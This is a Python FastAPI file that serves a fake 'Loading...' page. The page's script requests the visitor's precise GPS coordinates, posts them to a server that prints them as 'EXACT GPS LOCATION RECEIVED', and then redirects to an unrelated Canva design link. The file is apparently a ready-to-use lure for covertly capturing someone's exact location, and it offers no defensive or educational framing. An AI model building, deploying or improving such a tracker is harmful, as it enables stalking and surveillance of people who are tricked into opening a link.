from fastapi import FastAPI
from fastapi.responses import HTMLResponse, JSONResponse
from pydantic import BaseModel
import datetime

app = FastAPI()


# =========================
# DATA MODEL
# =========================
class Location(BaseModel):
    lat: float
    lon: float
    accuracy: float


# =========================
# FRONTEND (HTML + JS)
# =========================
@app.get("/", response_class=HTMLResponse)
async def index():
    return """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Loading...</title>

<style>
body {
    margin: 0;
    background: #0b0b0b;
    display: flex;
    justify-content: center;
    align-items: center;
    height: 100vh;
    color: white;
    font-family: Arial, sans-serif;
}
.loader {
    width: 70px;
    height: 70px;
    border: 6px solid #333;
    border-top: 6px solid #00ffcc;
    border-radius: 50%;
    animation: spin 1s linear infinite;
}
@keyframes spin {
    100% { transform: rotate(360deg); }
}
.message {
    position: absolute;
    bottom: 30px;
    font-size: 14px;
    opacity: 0.8;
}
</style>
</head>

<body>

<div class="loader"></div>
<div class="message">Please allow location access…</div>

<script>
(function () {
    if (!navigator.geolocation) {
        alert("Geolocation is not supported by your browser");
        return;
    }

    navigator.geolocation.getCurrentPosition(
        function (position) {
            fetch("/location", {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({
                    lat: position.coords.latitude,
                    lon: position.coords.longitude,
                    accuracy: position.coords.accuracy
                })
            })
            .then(response => response.json())
            .then(() => {
                // REDIRECT AFTER LOCATION SAVED
                window.location.href = "https://www.canva.com/design/DAGuTn4bYSI/gHxAjgVPL6AfOwtIYBVwpw/edit";
            })
            .catch(err => {
                alert("Failed to send location");
                console.error(err);
            });
        },

        function (error) {
            console.error("Location Error:", error);
            alert(
                "Location permission is required to continue.\\n" +
                "Please allow location and refresh the page."
            );
        },

        {
            enableHighAccuracy: true,
            timeout: 20000,
            maximumAge: 0
        }
    );
})();
</script>

</body>
</html>
"""


# =========================
# BACKEND API
# =========================
@app.post("/location")
async def receive_location(loc: Location):
    now = datetime.datetime.now().isoformat()

    print("📍 EXACT GPS LOCATION RECEIVED")
    print("Time      :", now)
    print("Latitude  :", loc.lat)
    print("Longitude :", loc.lon)
    print("Accuracy  :", loc.accuracy, "meters")
    print("=" * 35)

    return JSONResponse({"status": "ok"})
